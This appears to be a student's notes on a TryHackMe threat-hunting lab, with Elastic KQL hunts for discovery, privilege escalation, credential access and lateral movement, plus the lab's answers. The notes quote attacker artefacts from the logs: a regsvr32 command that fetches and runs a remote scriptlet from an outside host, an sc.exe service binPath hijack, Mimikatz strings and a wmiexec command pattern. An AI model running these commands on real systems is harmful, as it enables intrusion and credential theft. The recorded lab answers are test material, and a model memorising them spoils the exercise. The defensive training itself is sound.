# L2 - 8.3. Threat Hunting: Pivoting

### Task 1 - Introduction

Securing an organization against lateral movement requires continuous internal monitoring, network telemetry, and analytics to detect subtle anomalies, privilege escalations, and credential abuse before stealthy adversaries can expand their foothold across the network.

### Task 2 - Lab Setup

**Understanding Elastic Stack for Threat Hunting:** This room uses Elastic Stack as our threat hunting platform. We will work with two main indices, each containing different types of security data:

- **Winlogbeat:** Contains all Windows Event Logs and Sysmon events from Windows machines. This includes process execution, registry modifications, file creation, network connections, and other host-based activities.
- **Packetbeat:** Contains network traffic data, including DNS queries, HTTP requests, network connections, and other network-level artefacts from all hosts.

**Network Infrastructure and Assets:** The lab environment simulates a real organisation's network with multiple systems. Throughout this room, you will hunt for malicious activities across these assets. Each host plays a specific role in the network, and understanding their purpose helps you identify suspicious behaviour.

| Host | Operating System | Purpose |
| --- | --- | --- |
| INTSRV01 | Windows Server 2019 | Server running an internal web application used by the organisation. |
| WKSTN-1 | Windows 10 | Employee workstation on the internal network. |
| WKSTN-2 | Windows 10 | Employee workstation on the internal network. |
| DC01 | Windows Server 2019 | Domain controller of the internal network. **** |

### Task 3 - Tactic: Discovery

The [Discovery Tactic (TA0007)(opens in new tab)](https://attack.mitre.org/tactics/TA0007/) refers to the actions an attacker may take to better understand the systems and networks they have infiltrated. This involves identifying system and network configurations, finding sensitive data, or identifying other potential targets within the network. Common discovery methods include:

- **User Reconnaissance:** Using built-in commands like `whoami`, `net user`, `net localgroup`, or `qwinsta` for account enumeration and `dir` or `ls` for file and folder enumeration.
- **Host Reconnaissance:** Commands such as `hostname`, `wmic`, `ipconfig`, or `systeminfo` for gathering host information, `net start` or `sc.exe query` for service enumeration.
- **Internal Scanning:** Displaying ARP table via `arp` command, sweeping reachable assets via `ping`, and scanning open ports using tools like Nmap or PowerShell.
- **Internal Domain Reconnaissance:** Using built-in commands like `net * /domain` or `nltest /dclist`, or loading known PowerShell commands and scripts like PowerView or BloodHound to enumerate domain objects.

These discovery activities are typically used to enumerate information for subsequent tactics to complete the objective. This step is crucial in identifying an attacker's next steps to infiltrate the internal infrastructure. The common element across all discovery techniques is executing built-in commands or initiating network connections to gather information. In this task, we will hunt for three common discovery scenarios using Elastic Stack.

**1. Host Reconnaissance:** Host reconnaissance activities typically blend with legitimate system administration commands, making them difficult to distinguish. We will use the `winlogbeat-*` index to hunt for unusual host information reconnaissance from all hosts on July 9, 2023. System administrators commonly use built-in tools for host information gathering, but threat actors abuse them to collect important host information that can be leveraged to tailor potential attack vectors. Using the Discover tab, search for process creations (Sysmon Event ID 1) for common reconnaissance tools:

```json
winlog.event_id: 1 AND process.name: (whoami.exe OR hostname.exe OR net.exe OR systeminfo.exe OR ipconfig.exe OR netstat.exe OR tasklist.exe)
```

Add the following fields as columns:

- host.name
- user.name
- process.parent.command_line
- process.command_line

Sort the timestamp in ascending order to view the sequence of executions from earliest to latest.

![KQL query and results for host reconnaissance activity.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/e726a90eecb5c092ba657f5ce05a0557.png)

`bill.hawkins` has executed multiple enumeration tools on `WKSTN-2`, with all commands spawned by `cmd.exe`. While this might appear benign since system administrators typically use the command prompt for troubleshooting, a threat hunting perspective requires investigating the parent process of these commands to understand their origin. Get the parent process ID by clicking the dropdown of the first `whoami /priv` execution to find `process.parent.pid`.

![Parent process of whoami /priv execution.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/fec089cc4be37911265e7b7ec455a7db.png)

Using this parent PID, create a new KQL query focusing on the `cmd.exe` process creations on `WKSTN-2`:

```json
host.name: WKSTN-2* AND winlog.event_id: 1 AND process.pid: 6324
```

![Parent process of suspicious cmd.exe.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/0b2483557cc941ef746e6b2ec6ee11f6.png)

The `cmd.exe` was spawned by `PowerShell.exe` containing suspicious indicators like `IEX`, `downloadstring`, `-WindowStyle hidden`, and `-ep bypass`. These indicators suggest the downloaded script may be a reverse shell or command and control agent, confirming the suspicion of enumeration commands on `WKSTN-2`.

**2. Internal Network Scanning:** Internal network connections are presumed benign due to legitimate host services and user activity. However, from a threat hunting perspective, attackers blend into this traffic while enumerating reachable assets for potential pivot points. We will use the `packetbeat-*` index to hunt for unusual internal network connections, then correlate activity to processes via `winlogbeat-*`. Hunting should focus on July 9, 2023. Port scanning generates connections to unique destination ports. Create a visualisation table using Lens in the Visualize Library with the following configuration:

- Set Table Index (packetbeat), Rows (host.name, source.ip, destination.ip), and Metrics (Unique count of destination.port).
- Use the KQL query: `source.ip: 10.0.0.0/8 AND destination.ip: 10.0.0.0/8 AND destination.port < 1024`

![Potential port scanning activity discovered using a Lens table.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/8855123c7257c05b7d0fd5ebf57d7770.png)

Two hosts (`INTSRV01` and `WKSTN-2`) are highly notable as they generated connections to 1023 unique destination ports, indicating potential port scanning activity. Pivot to `winlogbeat-*` index using the Discover console to correlate network activity to associated processes. Use the following KQL query specifying source and destination addresses:

```json
winlog.event_id: 3 AND source.ip: 10.10.184.105 AND destination.ip: 10.10.122.219 AND destination.port < 1024
```

Add the following fields as columns:

- host.name
- user.name
- process.name
- destination.port

![Correlating the process associated with port scanning activity.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/e5bbdf92202ee58aa4c9ae0fc846563a.png)

The port scanning activity correlates to a process named `n.exe` originating from `WKSTN-2` targeting `INTSRV01`. This is suspicious since all connections were initiated by a user account, not a system or service account. 

**Note:** Only successful connections are logged by Sysmon Event ID 3, meaning all these ports logged were identified as open.

**3. Active Directory Enumeration:** Domain enumeration typically generates many LDAP queries, which is normal in Active Directory environments. From a threat hunting perspective, distinguishing benign LDAP activity from malicious enumeration requires focusing on unusual patterns and tools. Threat actors blend into regular traffic while harvesting Active Directory objects to tailor their potential attack vectors. We will use the `winlogbeat-*` index to hunt for unusual domain reconnaissance activity on July 9, 2023, focusing on LDAP connections. Using the Discover tab, hunt for processes that initiated LDAP network connections (port 389 for LDAP and port 636 for LDAP over SSL) using Sysmon Event ID 3:

```json
winlog.event_id: 3 AND source.ip: 10.0.0.0/8 AND destination.ip: 10.0.0.0/8 AND destination.port: (389 OR 636) AND NOT process.name: mmc.exe
```

**Note:** We exclude `mmc.exe` because this process typically generates benign LDAP connections.

Add the following fields as columns:

- host.name
- user.name
- process.name
- destination.port

![LDAP connections correlated to its associated processes.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/c7f5dfc2ec94bf900c23b106155e4632.png)

Three processes initiated LDAP connections, with one being highly notable: `SharpHound.exe`. This is a well-known reconnaissance and data collection tool used within Active Directory environments.

**Answer the questions below**

> What is the name of the account seen to be executing host enumeration commands on DC01?
> 

backupadm

![image.png](L2%20-%208%203%20Threat%20Hunting%20Pivoting/image.png)

> Following the port scanning activity investigation, what is the parent process of n.exe?
> 

powershell.exe

```json
winlog.event_id: 3 AND source.ip: 10.0.0.0/8 AND destination.ip: 10.0.0.0/8 AND destination.port: (389 OR 636) AND NOT [process.name](http://process.name/): mmc.exe
```

![image.png](L2%20-%208%203%20Threat%20Hunting%20Pivoting/image%201.png)

> What is the full command-line value of the SharpHound.exe process?
> 

"C:\Users\bill.hawkins\Documents\sharp\SharpHound.exe" -c all

![image.png](L2%20-%208%203%20Threat%20Hunting%20Pivoting/image%202.png)

### Task 4 - Tactic: Privilege Escalation

The [Privilege Escalation Tactic (TA0004)(opens in new tab)](https://attack.mitre.org/tactics/TA0004/) involves techniques that allow an attacker to gain higher privileges or permissions on a system or network. This is a crucial step in an attack because it provides increased access and control, allowing attackers to target sensitive data and modify critical system components. Common privilege escalation methods include:

- **Exploitation of vulnerabilities:** Using known userland and kernel exploits on unpatched hosts.
- **Usage of valid accounts:** Using `runas` commands with newly-discovered credentials or re-authenticating with a privileged account on the same machine.
- **Access control abuse:** Abusing overly permissive Access Control Lists (ACLs), allowing other accounts to grant or acquire additional permissions.
- **Host misconfiguration abuse:** Abusing insecure service configurations such as modifiable and restartable services or overwritable service binaries.

These escalation techniques transform low-privileged access into comprehensive system control, enabling the attacker to manipulate system components, access sensitive data, and progress deeper into the network. The common element across all privilege escalation techniques is abusing host and account configuration due to a lack of patches or security controls. In this task, we will hunt for two common privilege escalation scenarios using Elastic Stack.

**1. Abusing SeImpersonatePrivilege:** Successful privilege escalation attempts always generate activities from privileged accounts. When exploiting machine vulnerabilities, user access is typically elevated to the **NT Authority\System** account. We will use the `winlogbeat-*` index to hunt for processes spawned by the SYSTEM account, accompanied by a parent process executed by a low-privileged account on July 9, 2023. From a threat hunting perspective, detecting privilege escalation requires identifying abnormal privilege transitions.

Using the Discover tab, hunt for processes spawned by the SYSTEM account with unusual parent users:

```json
winlog.event_id: 1 AND user.name: SYSTEM AND NOT winlog.event_data.ParentUser: "NT AUTHORITY\SYSTEM"
```

[](https://cdn-images.tryhackme.com/room-icons/68d2c1e7ab94268f6271de1d-1771765213861)

**Note:** We exclude events where ParentUser is NT AUTHORITY\SYSTEM since these don't indicate privilege escalation.

Add the following fields as columns:

- host. name
- user.name
- process.parent.command_line
- process.command_line
- winlog.event_data.ParentUser

![KQL query for SYSTEM users with unusual parent user.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/fb8d932459bf8ca20d44ed591bc449fa.png)

One notable entry shows a process spawned by `IIS APPPOOL\DefaultAppPool` executing a binary named `spoofer.exe`, resulting in a SYSTEM account process. This is suspicious because the DefaultAppPool user is the default IIS Web Server account and doesn't typically execute unusual processes. This behaviour indicates potential remote code execution and successful privilege escalation. Analyse the details of the `spoofer.exe` process:

```json
winlog.event_id: 1 AND process.name: spoofer.exe
```

![KQL query results for spoofer.exe.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/522573dc5601b9f572128f46cdedfee4.png)

A suspicious encoded PowerShell command (parent process) spawned the spoofer process. Checking the binary hash in [VirusTotal(opens in new tab)](https://www.virustotal.com/gui/file/8524fbc0d73e711e69d60c64f1f1b7bef35c986705880643dd4d5e17779e586d) reveals it is **PrintSpoofer**, a known privilege escalation tool that abuses **SeImpersonatePrivilege** to gain SYSTEM access. The DefaultAppPool account has SeImpersonatePrivilege by default, which the attacker exploited to achieve privilege escalation.

![VirusTotal result using the hash of spoofer.exe.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/b8b4e357c738343cec6e59ff19709e6f.png)

**2. Excessive Service Permission Abuse:** Threat actors also hunt for excessive permissions assigned to their current account. One example is excessive service permissions allowing low-privileged users to modify and restart services running with privileged account context. From a threat hunting perspective, unusual service modifications combined with service restarts signal potential privilege escalation. We will use the `winlogbeat-*` index to hunt for potential service permission abuse on July 9, 2023. Hunt for registry modifications on service ImagePath values using Sysmon Event ID 13 (Registry Value Set):

```json
winlog.event_id: 13 AND registry.path: *HKLM\\System\\CurrentControlSet\\Services\\*\\ImagePath*
```

This query focuses on hunting registry modifications to the ImagePath registry key, which specifies what binary the service will execute.

Add the following fields as columns:

- host.name
- process.name
- registry.path
- winlog.event_data.Details (data written to the registry)

![KQL query for service registry modifications.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/f4a0a40b6cde7d51d542e7689832ce33.png)

Two notable events show modifications to service ImagePath values with `C:\Users\bill.hawkins\Documents\update.exe`. View surrounding documents on one of these modifications to see preceding and succeeding logs.

![View surrounding documents of SNMPTRAP.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/ac64aa6ee2cef2173d2845a786aa9d0d.png)

On the surrounding documents page, filter events to `winlog.event_id: 1` to focus on process creation events around the service modification.

![Filtered surrounding documents of SNMPTRAP modification.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/2c3a26fc6cd4a3f99d2d72c238d44b6d.png)

Prior to the SNMPTRAP registry modification, `sc.exe` was executed with arguments `config SNMPTRAP binPath= C:\Users\bill.hawkins\Documents\update.exe`. The user who initiated this command is **bill.hawkins**, likely a non-privileged account.

![Details of the process executed before SNMPTRAP's modification.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5e33ae8d2caaed1db49ad6cc789af3cd.png)

After the registry was modified, a `cmd.exe` process started the SNMPTRAP service. This indicates the service may have executed the binary in a privileged account context. Confirm this suspicion with the following query:

```json
winlog.event_id: 1 AND process.parent.name: services.exe AND process.name: update.exe
```

Add the following fields as columns:

- host.name
- process.parent.command_line
- user.name
- process.command_line

![Events related to the unusual update.exe process.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5a424e07170082ee62e71e9e305e5e2e.png)

The SYSTEM account spawned the `update.exe` binary, confirming the privilege escalation through SNMPTRAP service permission abuse.

**Answer the questions below**

> What is the full command-line value of the process spawned by spoofer.exe?
> 

regsvr32 /s /n /u /i:[http://www.oneedirve.xyz/321c3cf/teams.sct](http://www.oneedirve.xyz/321c3cf/teams.sct) scrobj.dll

![image.png](L2%20-%208%203%20Threat%20Hunting%20Pivoting/image%203.png)

> What is the name of the other service that was abused besides SNMPTRAP?
> 

Spooler

![image.png](L2%20-%208%203%20Threat%20Hunting%20Pivoting/image%204.png)

> What is the MD5 hash of the update.exe binary?
> 

0be0cd5d0f361be812e4eec615b9b5c4

```json
winlog.event_id: 1 AND [process.parent.name](http://process.parent.name/): services.exe AND [process.name](http://process.name/): update.exe
```

![image.png](L2%20-%208%203%20Threat%20Hunting%20Pivoting/image%205.png)

### Task 5 - Tactic: Credential Access

The [Credential Access Tactic (TA0006)(opens in new tab)](https://attack.mitre.org/tactics/TA0006/) involves attackers' methods to steal or discover valid account usernames and passwords (or hashes). This is a critical step for attackers, allowing them to escalate privileges or gain access to other systems or network resources. Common credential access methods include:

- **Credentials in disk or memory:** Dumping LSASS via Mimikatz or creating LSASS dump files, listing account information in Windows Registry via `reg.exe save hklm\sam`, or extracting DPAPI credentials with SharpDPAPI.
- **Credentials in files:** Harvesting credentials using `findstr /s/n/m/i password`, finding credential manager files (KeePass or SSH keys), and dumping browser credentials via SharpChrome or Firefox Decrypt.
- **Domain credentials:** Dumping domain credentials via DCSync or accessing Local Administrator credentials from LAPS.
- **Credential spraying:** Multiple failed login attempts of various accounts on a single workstation or failed login attempts on multiple workstations using a single account.

With valid credentials, attackers can masquerade as authorised users, traverse the network undetected, and gain administrative privileges. The collected credentials pave the way for other tactics such as lateral movement and privilege escalation, deepening the extent of the compromise. The common element across all credential access techniques is harvesting and gathering credentials to obtain further access on the compromised host or to jump to another workstation or server. In this task, we will hunt for three common credential access scenarios using Elastic Stack.

**1. LSASS Credential Dumping:** After gaining privileged access to a compromised host, threat actors harvest more credentials to move laterally. One prominent method is dumping LSASS credentials via Mimikatz or creating a dump file of the lsass.exe process, which contains in-memory credentials. We will use the `winlogbeat-*` index to hunt for potential LSASS credential dumping from all hosts on July 9, 2023. From a threat hunting perspective, recognising credential harvesting requires understanding typical credential access patterns and identifying anomalies.

**Hunting Mimikatz Execution:** Using the Discover tab, hunt for potential Mimikatz usage for credential dumping:

```json
winlog.event_id: 1 AND process.command_line: (*mimikatz* OR *DumpCreds* OR *privilege\:\:debug* OR *sekurlsa\:\:*)
```

[](https://cdn-images.tryhackme.com/room-icons/68d2c1e7ab94268f6271de1d-1771765213861)

**Note:** These are known strings used in command line queries to dump credentials via Mimikatz.

Add the following fields as columns:

- host.name
- user.name
- process.parent.command_line
- process.name
- process.command_line

![KQL query results showing events with strings related to mimikatz.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/6f484107fad54d9b4db3c74afac52060.png)

An attempt to dump LSASS credentials is visible from `WKSTN-1`. The attacker used the PowerShell version of Mimikatz (Invoke-Mimikatz.ps1) downloaded from GitHub.

**Hunting LSASS Process Dumping:** As an alternative to Mimikatz, threat actors use Task Manager to create a process dump of lsass.exe. Dump files generated by Task Manager are written to `C:\Users\*\AppData\Local\Temp\` and named using the format `processname.DMP`.

Hunt for file creations of lsass.DMP:

```json
winlog.event_id: 11 AND file.path: *lsass.DMP
```

Add the following fields as columns:

- host.name
- winlog.event_data.User
- process.name
- file.path

![KQL query results showing the events related to the creation of lsass.DMP file.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/c8dc5a47e55ab490fa1fba2aed0ceffb.png)

The account `bill.hawkins` dumped the LSASS process and created a file in his `AppData\Local\Temp` directory. This dump file can be used to retrieve stored credentials in the LSASS process.

**2. Credential Harvesting via DCSync:** DCSync abuses how domain controllers in an Active Directory network communicate and replicate data. Domain controllers synchronise directory information, including password hashes, via the Directory Replication Service Remote protocol (MS-DRSR). The replication request to a domain controller requires specific privileges that only Domain/Enterprise Admins and domain controller machine accounts have by default. We will use the `winlogbeat-*` index to hunt for unusual domain replication attempts on July 9, 2023. From a threat hunting perspective, detecting credential harvesting at the domain level requires understanding Active Directory replication patterns. Using the Discover tab, hunt for unusual replication attempts to the domain controller:

```json
winlog.event_id: 4662 AND winlog.event_data.AccessMask: 0x100 AND winlog.event_data.Properties: (*1131f6aa-9c07-11d1-f79f-00c04fc2dcd2* OR *1131f6ad-9c07-11d1-f79f-00c04fc2dcd2* OR *9923a32a-3607-11d2-b9be-0000f87a36b2* OR *89e95b76-444d-4c62-991a-0facbeda640c*)
```

This query uses Event ID 4662 for **Directory Service object access** to trace when a user attempts to access an Active Directory Domain Services object. The query includes replication privilege GUIDs and AccessMask 0x100 (Control Access) indicating the user has sufficient privileges to conduct replication.

Add the following fields as columns:

- host.name
- winlog.event_data.SubjectUserName
- winlog.event_data.AccessMask
- winlog.event_data.Properties

![KQL query results of events that indicate potential DCsync attack.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/05a523a61bab8339069db3f082bf4124.png)

The `backupadm` account has attempted a DCSync attack, indicating it is either a Domain Admin or Enterprise Admin. This account successfully dumped domain credentials from DC01.

![Domain Controller replication activity.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/9ee8c278a34a9a1ac767a2c5228e61ba.png)

Investigate the suspicious `backupadm` account by checking all process creation events spawned by it:

```json
winlog.event_id: 1 AND user.name: backupadm
```

Add the following fields as columns:

- host.name
- process.parent.command_line
- process.command_line

Sort the timestamp in ascending order to view process creation events from earliest to latest.

![Processes spawned by backupadm.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/91c1cb95ab5d0855de5dcfc5d727e7c0.png)

The account has executed unusual commands through cmd.exe, proving this account was compromised and used maliciously to dump domain credentials via DCSync.

**3. Brute-Forcing Accounts:** Brute-forcing attacks are focused on authentication events, generating multiple failed attempts before successfully retrieving a valid credential. We will use the `winlogbeat-*` index to hunt for account brute-forcing activity on July 9, 2023. From a threat hunting perspective, detecting credential spraying requires recognising abnormal patterns of failed authentication attempts. Create a visualisation table using Lens in the Visualize Library with the following configuration:

- Set Table Index (winlogbeat), Rows (host.name and user.name), and Metrics (count).
- Use the KQL query to list all failed logon attempts (Event ID 4625): `winlog.event_id: 4625`

![Lens table view of failed logon attempts.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/ca4d0a80314a6f6435495fd1da1f0dbb.png)

The account `jade.burke` has generated numerous failed login attempts to `WKSTN-1`. This unusual number warrants further investigation. Use the Discover tab with the following query:

```json
winlog.event_id: 4625 AND user.name: jade.burke
```

Add the following fields as columns:

- host.name
- user.name
- source.ip
- winlog.event_data.LogonType

![Events generated by failed logon attempts of jade.burke.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/2f0bb37ab17d4a24a1d3e58f64717a9e.png)

Failed authentication attempts originate from 10.10.184.105 with logon type 3 (Network), indicating authentication to a service via SMB or WinRM. To confirm if the user successfully authenticated after brute-forcing, replace the query with Event ID 4624:

```json
winlog.event_id: 4624 AND user.name: jade.burke AND source.ip: 10.10.184.105
```

Event ID 4624 is generated when a user successfully authenticates on a workstation or server.

![Successful authentication events of jade.burke.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/8c0d9f62c47d882c05c8c3cac7c19525.png)

The user successfully accessed `WKSTN-1`. Expand the investigation by checking processes spawned by this user on the workstation:

```json
host.name: WKSTN-1* AND winlog.event_id: 1 AND user.name: jade.burke
```

Add the following fields as columns:

- process.parent.command_line
- process.command_line

![Processes spawned by jade.burke.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/13532d13028ddba06c5984121e9e077a.png)

The user executed unusual commands on `WKSTN-1`, confirming that the `jade.burke` account was brute-forced and successfully used to authenticate and execute malicious commands.

**Answer the questions below**

> What is the name of the process that created the lsass.DMP file?
> 

Taskmgr.exe

![image.png](L2%20-%208%203%20Threat%20Hunting%20Pivoting/image%206.png)

> Out of the four GUIDs used to hunt DCSync, what is the value of the GUID seen in the existing logs?
> 

1131f6aa-9c07-11d1-f79f-00c04fc2dcd2

```json
winlog.event_id: 4662 AND winlog.event_data.AccessMask: 0x100 AND winlog.event_data.Properties: (*1131f6aa-9c07-11d1-f79f-00c04fc2dcd2* OR *1131f6ad-9c07-11d1-f79f-00c04fc2dcd2* OR *9923a32a-3607-11d2-b9be-0000f87a36b2* OR *89e95b76-444d-4c62-991a-0facbeda640c*)
```

![image.png](L2%20-%208%203%20Threat%20Hunting%20Pivoting/image%207.png)

> What is the name of the first process spawned by jade.burke on WKSTN-1?
> 

wsmprovhost.exe

![image.png](L2%20-%208%203%20Threat%20Hunting%20Pivoting/image%208.png)

### Task 6 - Tactic: Lateral Movement

The [Lateral Movement Tactic (TA0008)(opens in new tab)](https://attack.mitre.org/tactics/TA0008/) represents an attacker's techniques to navigate a network, leveraging the credentials and sessions harvested during previous attack phases. This could involve moving from one system to another using various methods:

- **Exploiting internal services:** Attacking internal servers running vulnerable applications or services such as web applications, printers, email services, and domain controllers.
- **Usage of legitimate admin tools:** Using legitimate administration tools such as PsExec, Windows Management Instrumentation, PowerShell remoting, and Remote Desktop Applications.
- **Authenticating with valid credentials:** Using plaintext passwords from discovered credentials or using Pass-the-Hash or Pass-the-Ticket to authenticate with dumped hashes.
- **Accessing sensitive information:** Authenticating to file, database, and cloud storage servers.

By accessing additional resources, attackers further their illicit activities, whether data exfiltration, system disruption, or setting up deeper footholds for future operations. The common element across all lateral movement techniques is authenticating and exploiting internal services and applications to gain remote access. The tactic focuses on pivoting from one host to another, leaving traces of internal network connections and valid authentications. In this task, we will hunt for two common lateral movement scenarios using Elastic Stack.

**1. Lateral Movement via WMI:** 

Windows Management Instrumentation (WMI) is widely used for system administration, monitoring, configuration management, and automation tasks in Windows environments. However, threat actors also use this functionality to execute commands remotely and establish access to remote targets. We will use the `winlogbeat-*` index to hunt for potential lateral movement via WMI from all hosts on July 9, 2023. From a threat hunting perspective, detecting WMI-based lateral movement requires understanding both legitimate administrative usage and attacker exploitation patterns. One standard indicator of WMI usage is the execution of the WmiPrvSE.exe process. This process spawns child processes when WMI is used to execute commands remotely. Using the Discover tab, hunt for unusual behaviour related to WMI:

`winlog.event_id: 1 AND process.parent.name: WmiPrvSE.exe`

Add the following fields as columns:

- host.name
- user.name
- process.parent.command_line
- process.command_line

Sort the timestamp in ascending order to view the sequence from earliest execution.

![Processes spawned by WmiPrvSE.exe.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/e7944e3a8174bfce710982236779185a.png)

`WmiPrvSE.exe` has spawned multiple `cmd.exe` processes on WKSTN-1 using the account `clifford.miller`. The commands executed through `cmd.exe` show an unusual pattern, writing output to `ADMIN$` or `C:\Windows\` directory. The pattern `cmd.exe /Q /c * \ 1> \\127.0.0.1\ADMIN$\* 2>&1` is attributed to Impacket's wmiexec.py, a known lateral movement tool, confirming the suspicion of the WmiPrvSE.exe events. Analyse the closest authentication event of clifford.miller to WKSTN-1 by using the View surrounding documents feature to hunt for login events near the first WMIExec execution.

![View surrounding documents button on the first WmiPrvSe.exe event.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/bac19fcdd1a837be3b129f9847b9fd56.png)

On the surrounding documents page, apply the following filters to find successful authentication events of `clifford.miller`:

- host.name: WKSTN-1.threathunting.thm
- user.name: clifford.miller
- winlog.event_id: 4624 (successful logon)

![Successful logon events surrounding the unusual WmiPrvSe.exe process.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/31b67c8bf5f88cf2884bd045740ddd92.png)

Inspect the event log before the `WmiPrvSE.exe` execution by clicking the dropdown button.

![Details of the authentication event before WmiPrvSe.exe.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/3cd6a4a23910a6ccc4d4eb8bcda60bce.png)

The authentication of `clifford.miller` is a **Network Logon** (Logon Type 3) originating from `10.10.184.105`. This identifies the potential source of the attack, which is likely also compromised since the attacker executes remote commands from this source IP.

**2. Authentication via Pass-the-Hash:** 

Threat actors utilise account hashes when plaintext passwords aren't available from dumped credentials. This technique is called Pass-the-Hash (PtH), allowing authentication without knowing the user's password by exploiting how NTLM stores and uses password hashes. We will use the `winlogbeat-*` index to hunt for indicators of Pass-the-Hash events from all hosts on July 9, 2023. From a threat hunting perspective, detecting Pass-the-Hash requires understanding NTLM authentication indicators and network logon anomalies.

Pass-the-Hash has specific indicators in network authentication:

- Event ID: 4624 (successful logon)
- Logon Type: 3 (Network)
- LogonProcessName: NtLmSsp
- KeyLength: 0 (no session key generated)

Using the Discover tab, hunt for potential Pass-the-Hash usage by translating these indicators into a KQL query:

`winlog.event_id: 4624 AND winlog.event_data.LogonType: 3 AND winlog.event_data.LogonProcessName: *NtLmSsp* AND winlog.event_data.KeyLength: 0`

Add the following fields as columns:

- host.name
- user.name
- process.name

Sort the timestamp in ascending order to view the sequence from earliest execution.

![Potential pass-the-hash events seen using the KQL query.](https://cdn-images.tryhackme.com/user-uploads/6645aa8c024f7893371eb7ac/room-content/6645aa8c024f7893371eb7ac-1782217054487.png)

Two users (excluding ANONYMOUS LOGON, a known false positive) have potentially authenticated to WKSTN-1 via Pass-the-Hash. The authentication of `clifford.miller` originated from the presumed compromised workstation `10.10.184.105`.

![Source of suspicious authentication event.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/e9f379e927bec5c26779687e7cc5764b.png)

Focus on clifford.miller's first log entry using the View surrounding documents feature.

![View surrounding documents button for the first potential pass-the-hash activity.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/3528dcea544a58043ecc61ace70f0554.png)

On the surrounding documents page, apply the following filters to find all subsequent process creation events made by `clifford.miller`:

- host.name: WKSTN-1.threathunting.thm
- user.name: clifford.miller
- winlog.event_id: 1 (process creation)

![Process creation events surrounding the potential pass-the-hash activity.](https://cdn-images.tryhackme.com/user-uploads/6645aa8c024f7893371eb7ac/room-content/6645aa8c024f7893371eb7ac-1782217054509.png)

Multiple `cmd.exe` executions are visible. Expand a subsequent log to investigate further.

![Details of the subsequent event right after the potential pass-the-hash activity.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/642e82d9bcc09a3584fae1684cf7565d.png)

The next `cmd.exe` execution relates to the WMIExec execution from the previous investigation. This confirms the suspicion of Pass-the-Hash activity by `clifford.miller` since wmiexec.py can use hashes to authenticate and execute commands remotely. The combination of two unusual sequential events significantly increases the likelihood of suspicious activity.

**Answer the questions below**

> What is the name of the account that also used `WMIExec` on WKSTN-1 aside from `clifford.miller`?
> 

 jade.burke

![image.png](L2%20-%208%203%20Threat%20Hunting%20Pivoting/image%209.png)

> Excluding the false positive account, how many events were generated by potential Pass-the-Hash authentications?
> 

 10

except anonymous login

![image.png](L2%20-%208%203%20Threat%20Hunting%20Pivoting/image%2010.png)

> Excluding the executions of the `cd` command, what is the full command-line value of the subsequent process spawned after the first successful PtH authentication of `clifford.miller`?
> 

 cmd.exe /Q /c whoami 1> \\127.0.0.1\ADMIN$\__1688924047.711874 2>&1

run the query below: 

```json
winlog.event_id: 4624 AND winlog.event_data.LogonType: 3 AND winlog.event_data.LogonProcessName: *NtLmSsp* AND winlog.event_data.KeyLength: 0
```

add the filter” 

- host.name: WKSTN-1.threathunting.thm
- user.name: clifford.miller
- winlog.event_id: 1 (process creation)

### **Task 7 - Conclusion**

- Understand the attacker's mindset in moving inside the compromised internal network
- Correlate succeeding actions executed by an attacker after establishing persistent and continuous internal access
- Differentiate suspicious host and network events from benign ones
- Get acquainted with the MITRE Tactics involved once an attacker attempts to jump from one machine to another